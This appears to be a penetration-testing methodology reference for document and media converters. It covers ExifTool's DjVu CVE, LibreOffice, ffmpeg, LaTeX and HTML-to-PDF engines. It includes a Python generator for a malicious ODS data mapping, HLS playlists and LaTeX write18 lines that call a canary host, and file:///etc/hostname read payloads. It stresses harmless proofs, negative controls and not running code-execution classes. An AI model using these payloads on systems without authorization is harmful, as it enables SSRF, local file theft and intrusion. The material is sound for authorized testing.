# Document and media processing — ExifTool, LibreOffice, ffmpeg, LaTeX, HTML-to-PDF

§4–§8 plus reporting shape; the converter fingerprint (§1), ImageMagick and Ghostscript are in `skill_ref('web-injection-other', 'document-media-fingerprint-image')`.

## 4. ExifTool (DjVu, CVE-2021-22204)

Fingerprint: server returns/uses image metadata (dimensions, camera, author), or `exiftool` appears in error strings; `-ver` in an error banner; metadata fields in responses equal to exiftool tag names. ExifTool 7.44 and up affected (CISA KEV); fixed in 12.24. Class: crafted DjVu annotation chunk reaches an `eval` in ExifTool's DjVu parser; reachable when the upload can be named/sniffed as DjVu (exiftool detects by content, so a `.jpg` containing a DjVu structure works in many pipelines) and exiftool parses it.

Safe proof: version first (`exiftool -ver` equivalent, or tag `ExifToolVersion` when the app echoes it): version < 12.24 and ≥ 7.44 is the finding. Exercise only with an OOB DNS canary where gated (annotation that performs a single `nslookup`/`curl` to the canary; no file write). Negative control: the same DjVu carrier with an inert annotation; interactions must appear only for the active one. Public tooling (e.g. exiftool-djvu exploit generators) is lab-only for shells; take the canary variant. Completion: version + (when gated) OOB interaction.

## 5. LibreOffice / soffice / unoconv

Fingerprint: DOC/DOCX/ODT/XLSX/PPTX accepted and converted to PDF/PNG; `LibreOffice` Producer. Questions in order:

1. **External content.** ODT/DOCX/XLSX can reference external images, linked files and OLE/`xlink:href` targets. Put an `<draw:image xlink:href="http://CANARY/x.png">` (ODT `content.xml`) or a DOCX `<a:blip r:link>` / `TargetMode="External"` relationship to the canary; interaction shows the converter fetches linked content (SSRF; continue with `skill_ref('web-injection-ssrf', 'detection-vectors')`).
2. **File read via linked content.** `file:///etc/hostname` as a linked image or text-section source (`text:section-source xlink:href`, ODS `WEBSERVICE()`/`HYPERLINK`, linked sheet `='file:///etc/hostname'#$Sheet1.A1`) can render file contents into the converted output; behaviour depends on version and the "update links" setting, so test each shape and log which one rendered. Harmless known file only; link update is often off in headless mode and then returns nothing, which is a negative result, not a failure of the test.
3. **Macros.** Check macro security level (default High/Very High in current releases; headless conversion does not run document macros unless the level was lowered). Test with a document whose macro does nothing but a marker/no-op or OOB DNS only where gated, and only if the engagement permits; a lowered level is a configuration finding on its own.
4. **XXE/zip.** Office files are zips of XML: XXE in the converter's XML parsing → `skill_ref('web-injection-xml', …)`; zip-slip/symlinks in unpackers → `file-upload` reference.

5. **Data sources.** Questions 1 to 3 answered no do not close the engine: a spreadsheet's data source asks neither setting → "A spreadsheet that loads its data source on conversion", below.

Evidence: canary interactions with UA; the converted output with the known file's text. Cleanup: remove uploaded test documents. Completion: external fetch yes/no, local read yes/no, macros state known, data source loaded yes/no.

### A spreadsheet that loads its data source on conversion

**Assumption:** a document reaches outside itself through links, which the update-links setting holds, or macros, which the security level holds. A Calc sheet can also name an external CSV file or URL that fills a cell range (a data mapping), and affected builds fetch it while they import the sheet, under neither setting.

**Signal:** `LibreOffice` in the output's Producer, or `soffice`/`unoconv` behind a convert, preview or thumbnail feature that takes `.ods`; linked images and sections came back empty.

**Test:** one sheet, one mapped cell, so that only the first line of the source reaches the output. The converter may read all of it: name a tiny harmless file, or a tiny answer of the canary. Save as `ods.py`:

```python
import sys, zipfile
from xml.sax.saxutils import quoteattr
url, out = sys.argv[1:]
mime = "application/vnd.oasis.opendocument.spreadsheet"
ns = "urn:oasis:names:tc:opendocument:xmlns:"
content = f'''<office:document-content xmlns:office="{ns}office:1.0" xmlns:table="{ns}table:1.0" xmlns:text="{ns}text:1.0"
 xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0"
 xmlns:xlink="http://www.w3.org/1999/xlink" office:version="1.3"><office:body><office:spreadsheet>
<table:table table:name="S"><table:table-row><table:table-cell office:value-type="string"><text:p>NOT-LOADED</text:p>
</table:table-cell></table:table-row></table:table>
<table:database-ranges><table:database-range table:name="r" table:target-range-address="S.A1:S.A1"/></table:database-ranges>
<calcext:data-mappings><calcext:data-mapping xlink:href={quoteattr(url)} calcext:provider="org.libreoffice.calc.csv"
 calcext:id="0" calcext:database-name="r"/></calcext:data-mappings>
</office:spreadsheet></office:body></office:document-content>'''
manifest = f'''<manifest:manifest xmlns:manifest="{ns}manifest:1.0" manifest:version="1.3">
<manifest:file-entry manifest:full-path="/" manifest:media-type="{mime}"/>
<manifest:file-entry manifest:full-path="content.xml" manifest:media-type="text/xml"/></manifest:manifest>'''
with zipfile.ZipFile(out, "w") as z:                # the mimetype entry comes first, uncompressed
    for name, text in ("mimetype", mime), ("content.xml", content), ("META-INF/manifest.xml", manifest):
        z.writestr(name, text)
```

```bash
python3 ods.py http://<CANARY>/m.csv canary.ods       # 1. does the converter fetch it
python3 ods.py file:///etc/hostname host.ods          # 2. a harmless local file
python3 ods.py file:///nonexistent none.ods           # control
pdftotext -layout <converted>.pdf -                   # the cell of each output
```

| Cell in the output | Reads as |
|---|---|
| the source's first line | loaded: local read, or a fetch whose answer you see |
| empty, as in the control | the mapping ran and the source gave nothing: missing, unreadable or unreachable |
| `NOT-LOADED` | this build does not run the mapping |

**Proof:** the server's own hostname in the output of `host.ods` and an empty cell for the control, or the request at the canary from the converter's address, whose User-Agent gives the exact version. `http://` to an internal address is SSRF with the answer shown: `skill_ref('web-injection-ssrf', 'detection-vectors')`, within its limits.

**Not it:** a fetch from a scanner or a previewer in the browser; the text of a file you uploaded; another engine that reads `.ods` (check the Producer of this output, not of another format's).

**Siblings**, each with a condition of its own, so `NOT-LOADED` clears the CSV mapping alone:
- A pivot table on a database source, forced by a `GETPIVOTDATA` formula, reads a folder as a database. It was closed in later builds than the mapping: compare the exact version with the vendor's advisories.
- Only `.odt` or `.odp` accepted: a sheet embedded as an object is loaded too when it carries styles and has no preview image.
- Video in an `.odp`: a playlist read by GStreamer shows a local file as pixels. It needs the "bad" plugin set, rare on servers, and hand-made media headers.
- Rate, do not run: the database document behind a mapping or a pivot names its own Java driver and class path, a remote URL included, and built-in engines write files; both end in code execution. The same holds for an `.odb` passed off as another OpenDocument file, whose event handlers run without the macro check in headless conversion, and for a `.docx` whose bound content controls write a file when it is saved or exported as `.docx`. Report these as "version in affected range, not exercised".

## 6. ffmpeg

Fingerprint: video/audio upload with thumbnails/transcoding; `Lavf` encoder tag; ffmpeg error strings; OOB UA `Lavf`. Class: HLS playlists (`.m3u8`) make ffmpeg open referenced URLs/protocols. CVE-2016-1897 (concat protocol) and CVE-2016-1898 (subfile protocol) in FFmpeg 2.x allowed local file read exfiltrated in the URL of an HTTP request. Modern ffmpeg restricts protocols for HLS segments by default (`protocol_whitelist`), so run the stages in this order:

1. SSRF stage: `#EXTM3U\n#EXT-X-MEDIA-SEQUENCE:0\n#EXTINF:1.0,\nhttp://CANARY/seg.ts\n#EXT-X-ENDLIST`, uploaded as `.m3u8`/or renamed to an accepted video extension (ffmpeg sniffs content, so mislabelling often works). Interaction = SSRF; continue via `skill_ref('web-injection-ssrf', 'detection-vectors')`.
2. File-read stage (only if stage 1 shows ffmpeg honours playlist URLs and the version is old or protocols are widened): local `file:` segment or `concat:`/`subfile` forms; proof is a harmless file whose first line appears in the outbound URL or in the output frame. Treat a `Protocol not on whitelist` error as the negative result and record it.
3. Gray-box: inspect the invocation for `-protocol_whitelist`, `-allowed_extensions ALL`, and user-controlled input paths.

Completion: remote fetch yes/no; local protocol blocked/allowed with the exact error.

## 7. LaTeX

Fingerprint: "export to PDF" with user text/math, `pdfTeX`/`LaTeX` Producer, `! Undefined control sequence` errors on unbalanced `\`. Shell-escape modes: `-no-shell-escape` (off), restricted (default in TeX Live: a short allow-list of commands such as `bibtex`, `kpsewhich`), `-shell-escape` (full). Steps:

1. **Control**: `\textbf{x}` renders; `\undefinedcommandzz` errors (confirms TeX parses your input).
2. **File read**: `\input{/etc/hostname}` (renders the file as TeX; text with special chars errors, which still leaks via the log) or `\newread\f \openin\f=/etc/hostname \readline\f to\l \l`. Many sandboxes use `openin_any=p` (paranoid: blocks absolute paths and `..`) in `texmf.cnf`; a `tex: not allowed` style refusal is the negative result.
3. **Shell escape state**: `\immediate\write18{…}` is attempted only to prove restricted/full: ordinary check is a harmless allow-listed construct, then OOB DNS (`\immediate\write18{nslookup CANARY}`) where gated. In restricted mode non-allow-listed commands print a notice in the log instead of running; that notice proves the mode. No file-writing, no output-bearing commands.
4. `\usepackage{verbatim}`/`\verbatiminput{/etc/hostname}` avoids special-character failures on file reads.

Evidence: rendered PDF text or log excerpt with the known file's content; canary interaction. Completion: parse yes/no, read allowed/blocked, write18 mode named.

## 8. HTML-to-PDF generators

Fingerprint by PDF `Producer`/`Creator` and by the OOB UA (§1). All three load subresources, which makes them SSRF/file-read engines; chain results through `skill_ref('web-injection-ssrf', 'detection-vectors')` (cloud metadata: `skill_ref('web-injection-ssrf', 'metadata-endpoints')`).

- **wkhtmltopdf** (QtWebKit, old): `<iframe src="file:///etc/hostname">`, `<img src=…>`, `<link rel=attachment href="file:///…">` (older builds embed the file as PDF attachment), JS executes; since 0.12.6 local file access is disabled by default unless `--enable-local-file-access` is passed. Test remote first (canary), then `file:`; a `ProtocolUnknownError`/blocked access message is the negative result. The project is archived upstream, so a present install is itself a finding.
- **Headless Chrome / Puppeteer / Playwright**: JS runs; remote fetch is standard. `file://` works from a `file://` origin or when launched with `--allow-file-access-from-files`/`--disable-web-security`; a page set via `setContent` has an `about:blank` origin and cannot read `file://` via fetch/XHR but `<iframe src=file:///…>` visibility depends on flags, so test each. Read `window.location`/`document.URL` rendering to learn the origin. Also test `--no-sandbox` presence and a debugging port (`--remote-debugging-port` reachable on localhost via SSRF) as separate findings.
- **WeasyPrint**: no JS; fetches `<img>`, `<link rel=stylesheet>`, `@import`, `url()`, and `<link rel=attachment href=…>` embeds the target as a PDF attachment, including `file://` unless a custom `url_fetcher` blocks it; defaults changed since v53, so check the version in the Producer string. Proof: attachment of `/etc/hostname`, extracted with `pdfdetach -list out.pdf`/`pdfdetach -saveall`.

Negative controls: the same HTML with an unresolvable host, and a bare `file:///nonexistent`, to tell fetch-and-embed from template echo. Template injection into the HTML (user text in the document) is the usual entry: reflect-test with `<b>x</b>` first; if reflected, XSS-in-PDF becomes SSRF/file read. Completion: remote fetch, local file access, JS execution each yes/no, with the evidence artefact.

## Reporting shape

Per pipeline: engine + version + how fingerprinted; capability ladder reached (fetch / local read / execution-surface); the exact artefact (canary log line with UA, decoded harmless file); the negative controls; cleanup done; and any RCE class recorded as "version in affected range" when not exercised.
